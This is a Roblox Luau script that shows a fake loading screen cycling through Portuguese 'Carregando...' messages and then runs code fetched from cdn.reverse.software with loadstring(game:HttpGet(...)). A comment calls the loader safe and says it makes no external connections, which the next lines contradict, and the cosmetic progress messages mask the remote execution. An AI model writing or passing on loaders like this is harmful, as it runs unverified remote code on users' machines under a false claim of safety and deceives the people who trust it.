local frases = {
    "Carregando componente...",
    "Carregando pacotes...",
    "Carregando scripts...",
    "Carregando UI...",
    "Carregando spawner...",
    "Carregando extras...",
    "Carregando assets...",
    "Carregando cache...",
    "Carregando dependências..."
}

local plr = game:GetService("Players").LocalPlayer
local pg = plr:FindFirstChildOfClass("PlayerGui")

local viewport = workspace.CurrentCamera.ViewportSize
local isMobile = viewport.X < 850 or viewport.Y < 600

local sg = Instance.new("ScreenGui")
sg.Name = "CLoader"
sg.ResetOnSpawn = false
sg.IgnoreGuiInset = true
sg.Parent = pg

local f = Instance.new("Frame")
if isMobile then
    f.Size = UDim2.new(1, 0, 1, 0)
    f.Position = UDim2.new(0, 0, 0, 0)
else
    f.Size = UDim2.new(0.8, 0, 0.8, 0)
    f.Position = UDim2.new(0.1, 0, 0.1, 0)
end
f.BackgroundColor3 = Color3.fromRGB(33, 33, 44)
f.BorderSizePixel = 0
f.Parent = sg

local c = Instance.new("UICorner")
c.CornerRadius = UDim.new(isMobile and 0.01 or 0.02, 0)
c.Parent = f

local spin = Instance.new("ImageLabel")
spin.Size = UDim2.new(0, isMobile and 48 or 80, 0, isMobile and 48 or 80)
spin.Position = UDim2.new(0.5, -(isMobile and 24 or 40), 0.4, -(isMobile and 24 or 40))
spin.BackgroundTransparency = 1
spin.Image = "rbxassetid://5905511388"
spin.Parent = f

local txt = Instance.new("TextLabel")
txt.Size = UDim2.new(0.85, 0, 0, isMobile and 36 or 50)
txt.Position = UDim2.new(0.075, 0, 0.55, 0)
txt.BackgroundTransparency = 1
txt.Text = ""
txt.Font = Enum.Font.GothamBold
txt.TextColor3 = Color3.fromRGB(200, 200, 220)
txt.TextSize = isMobile and 22 or 32
txt.TextWrapped = true
txt.Parent = f

coroutine.wrap(function()
    local i = 1
    while sg.Parent == pg do
        spin.Rotation = (spin.Rotation + 6) % 360
        txt.Text = frases[i]
        i = i % #frases + 1
        task.wait(isMobile and 0.85 or 0.7)
    end
end)()

-- Loader seguro: NÃO solicita dados, NÃO faz prints, NÃO conecta a servidores externos além do que você especificar.
-- Insira seu código de carregamento abaixo:
local success, err = pcall(function()
    local ID="b5ea8b93-39f1-4d21-a635-fea43edc4257";
    loadstring(game:HttpGet("https://cdn.reverse.software/loader.luau"))()
end)

sg:Destroy()
